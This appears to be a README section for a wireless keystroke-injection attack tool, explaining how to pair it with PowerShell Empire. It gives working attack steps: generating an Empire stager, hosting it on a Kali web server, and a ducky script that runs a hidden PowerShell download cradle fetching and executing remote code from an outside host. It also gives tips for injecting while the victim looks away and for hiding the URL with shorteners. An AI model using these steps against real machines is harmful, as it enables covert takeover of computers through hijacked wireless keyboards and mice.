# Keyboard Layout

Some users have reported that special characters do not work correctly. This is likely caused by not using a standard US keyboard layout. We are aware of the issue and will be working to add a --layout option.

# Usage With Powershell Empire

The default ducky stager used in Empire is not recommended. The reason for this is simple: When you use a USB rubber ducky, the assumption is that the user is not physically present. However, when attacking wirelessly, you may have to inject your attack while the user looks away or becomes momentarily distracted. Speed is of the essence.

The other factor to consider is whether the target device uses NRF frames that incorporate sequence numbering. All MS wireless devices use a 16-bit sequence number field. This means that if the user starts moving their mouse while you're injecting, the sequence numbers of the frames you're sending won't line up anymore. This will result in dropped keystrokes.

The default ducky stager looks something like this:

```
DELAY 3000
GUI r
DELAY 1000
STRING cmd
ENTER
DELAY 2000
STRING powershell -W Hidden -nop -noni -enc <Base64 Payload>
ENTER
```

First of all, we do not need the initial delay. The USB device is already detected, so there's no wait time to install drivers. Second, most machines can display the run dialog in less than 200ms. Finally, we don't really need to launch from a command prompt.

To shorten the attack, startup Empire and create a launcher. After the launcher is configured and running, create a stager:

```
(Empire) > usestager launcher
(Empire: stager/launcher) > set Listener 1
(Empire: stager/launcher) > set Base64 False
(Empire: stager/launcher) > set OutFile launcher.ps1
(Empire: stager/launcher) > generate

[*] Stager output written out to: launcher.ps1
```

For this next part I'll assume you're using Kali Linux. Move the generated file to the Apache directory and start the apache2 service:

```
root@kali:~/empire# cp launcher.ps1 /var/www/html/p
root@kali:~/empire# service apache2 start
```

Now your payload can leverage the initial stage via a standard PS download cradle. For example, my ducky script looks like this:

```
GUI r
DELAY 200
STRING powershell -W Hidden -nop -noni -c "IEX (New-Object Net.Webclient).downloadstring('http://192.168.1.5/p')"
ENTER
```

We've now cut our time down to less than 1 second, which will make our attack much more reliable.

There are many other ways to gain initial code execution. [@subTee](https://twitter.com/subTee) has a few examples such as [this gem](https://twitter.com/subTee/status/754303882130358272). Be creative. URL shorteners are your friend.

# Usage with Metasploit

TODO